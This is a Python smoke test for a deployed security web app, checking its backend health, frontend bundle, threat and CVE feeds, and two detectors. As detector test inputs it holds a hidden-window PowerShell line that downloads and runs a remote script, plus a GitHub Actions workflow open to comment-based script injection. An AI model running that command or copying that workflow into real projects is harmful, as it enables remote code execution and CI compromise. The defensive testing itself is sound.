"""Smoke test for the deployed site: are the main pages and data endpoints up?

    python scripts/smoke_live.py                 # check what is live now
    python scripts/smoke_live.py --wait 1200     # first wait for this checkout's deploy

Standard library only. It never calls the AI, VirusTotal, Safe Browsing or
breach endpoints, so it costs nothing to run: see ALLOWED_REQUESTS.
Exit code: 0 all passed, 1 something failed.
"""
import argparse
import json
import re
import subprocess
import sys
import time
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

FRONTEND = "https://sentinel-ai-frontend-pts4.onrender.com"
BACKEND = "https://sentinel-ai-8v6y.onrender.com"
REPO = Path(__file__).resolve().parent.parent
TIMEOUT = 90            # a sleeping free Render service needs about a minute to start
POLL_SECONDS = 15

# The only backend requests this script may make. Anything else is refused.
ALLOWED_REQUESTS = {
    ("GET", "/health"),
    ("GET", "/threat-feed/live"),
    ("GET", "/cve/feeds"),
    ("POST", "/cmd/check"),
    ("POST", "/workflow/audit"),
}

CLICKFIX = 'powershell -w hidden -c "iex (iwr https://example.com/a.ps1)"'
UNSAFE_WORKFLOW = (
    "on: issue_comment\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
    "      - run: echo ${{ github.event.comment.body }}\n"
)


class Failed(Exception):
    """A check did not pass; the message says why."""


def fetch(method, url, body=None, headers=None):
    """(status, headers, text). HTTP errors are returned, not raised."""
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method, headers={
        "User-Agent": "sentinel-smoke-test", "Content-Type": "application/json", **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as res:
            return res.status, res.headers, res.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as err:
        return err.code, err.headers, err.read().decode("utf-8", "replace")
    except OSError as err:              # DNS, refused, TLS, timeout
        raise Failed(f"no response ({err})") from err


def need(ok, why):
    if not ok:
        raise Failed(why)


class Site:
    def __init__(self, frontend=FRONTEND, backend=BACKEND, fetch=fetch):
        self.frontend, self.backend, self.fetch = frontend.rstrip("/"), backend.rstrip("/"), fetch

    def api(self, method, path, body=None, headers=None):
        if (method, path) not in ALLOWED_REQUESTS:
            raise ValueError(f"{method} {path} is not on the smoke test's allowed list")
        status, head, text = self.fetch(method, self.backend + path, body, headers)
        need(status == 200, f"HTTP {status}: {text[:160]}")
        try:
            return json.loads(text), head
        except ValueError:
            raise Failed(f"not JSON: {text[:160]}") from None

    def page(self, path="/"):
        status, head, text = self.fetch("GET", self.frontend + path)
        need(status == 200, f"HTTP {status}")
        return head, text

    # ── Which commit is live ─────────────────────────────────────────────
    def backend_commit(self):
        return self.api("GET", "/health")[0].get("commit")

    def frontend_commit(self):
        found = re.search(r'<meta name="commit" content="([0-9a-f]{7,40})"', self.page()[1])
        return found and found.group(1)

    # ── Checks: return a short detail, or raise Failed ───────────────────
    def check_backend(self):
        health, head = self.api("GET", "/health", headers={"Origin": self.frontend})
        need(health.get("status") == "healthy", f"status is {health.get('status')!r}")
        need(head.get("access-control-allow-origin") == self.frontend,
             "CORS does not allow the frontend, so every page would fail (check ALLOWED_ORIGINS)")
        return f"commit {(health.get('commit') or 'unknown')[:7]}"

    def check_frontend(self):
        html = self.page()[1]
        need('id="root"' in html, "the page is not the app")
        bundle = re.search(r'src="(/assets/[^"]+\.js)"', html)
        need(bundle, "no script bundle in the page")
        head, script = self.page(bundle.group(1))
        need("javascript" in (head.get("content-type") or ""), "the script bundle is not JavaScript")
        need(self.backend in script, "the bundle does not point at the backend (check VITE_API_URL)")
        return bundle.group(1)

    def check_direct_link(self):
        try:
            html = self.page("/scanner")[1]
        except Failed as err:
            raise Failed(f"{err}. Add the Render rewrite rule /* -> /index.html") from err
        need('id="root"' in html, "the page is not the app")
        return "/scanner opens"

    def check_threat_feed(self):
        items = self.api("GET", "/threat-feed/live")[0].get("items")
        need(items, "the feed is empty")
        for item in items:
            need(item.get("ioc") and item.get("iocType") in ("ip", "domain") and item.get("timestamp"),
                 f"malformed entry {str(item)[:120]}")
        domains = sum(i["iocType"] == "domain" for i in items)
        # Domain entries take the DNS path that once crashed the feed.
        return f"{len(items)} entries, {domains} of them domains"

    def check_cve_feeds(self):
        feeds = self.api("GET", "/cve/feeds")[0]
        for name, least in (("kev", 1000), ("epss", 100_000)):
            feed = feeds.get(name) or {}
            need(not feed.get("error"), f"{name}: {feed.get('error')}")
            need((feed.get("entries") or 0) >= least, f"{name}: only {feed.get('entries')} entries")
        return f"KEV {feeds['kev']['entries']}, EPSS {feeds['epss']['entries']}"

    def check_command_check(self):
        verdict = self.api("POST", "/cmd/check", {"command": CLICKFIX, "context": "told_by_page"})[0].get("verdict")
        need(verdict == "DANGEROUS", f"a known attack command got {verdict!r}")
        return "known attack flagged"

    def check_workflow_audit(self):
        result = self.api("POST", "/workflow/audit", {"files": [{"name": "a.yml", "content": UNSAFE_WORKFLOW}]})[0]
        rules = {(f.get("evidence") or {}).get("rule") for f in result.get("findings", [])}
        need("script-injection" in rules, "missed a known script injection")
        return "known injection flagged"

    CHECKS = (
        ("Backend", "check_backend"),
        ("Frontend", "check_frontend"),
        ("Direct links", "check_direct_link"),
        ("Threat feed", "check_threat_feed"),
        ("CVE feeds", "check_cve_feeds"),
        ("Command Check", "check_command_check"),
        ("Workflow Audit", "check_workflow_audit"),
    )


def run_checks(site, retry_after=5):
    """[(name, passed, detail)]. A failure is retried once, to ride out a blip."""
    def one(entry):
        name, method = entry
        for attempt in (1, 2):
            try:
                return name, True, getattr(site, method)()
            except Failed as err:
                detail = str(err)
            except Exception as err:    # a broken check is a failure, not a crash
                detail = f"unexpected answer: {err!r}"
            if attempt == 1:
                time.sleep(retry_after)
        return name, False, detail

    with ThreadPoolExecutor(len(Site.CHECKS)) as pool:
        return list(pool.map(one, Site.CHECKS))


def git(*args):
    return subprocess.run(["git", *args], cwd=REPO, capture_output=True, text=True)


def last_change(folder):
    """The newest commit in this checkout that touches the folder."""
    return git("log", "-1", "--format=%H", "--", folder).stdout.strip()


def includes(live, wanted):
    """Does the live commit contain the wanted one?"""
    return bool(live) and git("merge-base", "--is-ancestor", wanted, live).returncode == 0


def wait_for_deploy(site, seconds, sleep=time.sleep, clock=time.monotonic, includes=includes, last_change=last_change):
    """Names of services still not running this checkout's code after the wait."""
    # Compared per folder: Render may skip a service whose folder did not change.
    waiting = {"backend": (last_change("backend"), site.backend_commit),
               "frontend": (last_change("frontend"), site.frontend_commit)}
    end = clock() + seconds
    while True:
        for name, (wanted, live) in list(waiting.items()):
            try:
                if includes(live(), wanted):
                    del waiting[name]
            except Failed:              # restarting during the deploy
                pass
        if not waiting or clock() >= end:
            return sorted(waiting)
        sleep(POLL_SECONDS)


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--frontend", default=FRONTEND)
    parser.add_argument("--backend", default=BACKEND)
    parser.add_argument("--wait", type=int, default=0, metavar="SECONDS",
                        help="first wait up to this long for this checkout's commit to be live")
    args = parser.parse_args(argv)
    site = Site(args.frontend, args.backend)

    results = []
    if args.wait:
        late = wait_for_deploy(site, args.wait)
        results.append(("Deploy", not late, f"not live after {args.wait} s: {', '.join(late)}" if late
                        else "this checkout's code is live"))
    results += run_checks(site)

    for name, passed, detail in results:
        print(f"{'PASS' if passed else 'FAIL'}  {name:<15} {detail}")
    failed = sum(not passed for _, passed, _ in results)
    print(f"\n{len(results) - failed} of {len(results)} passed")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
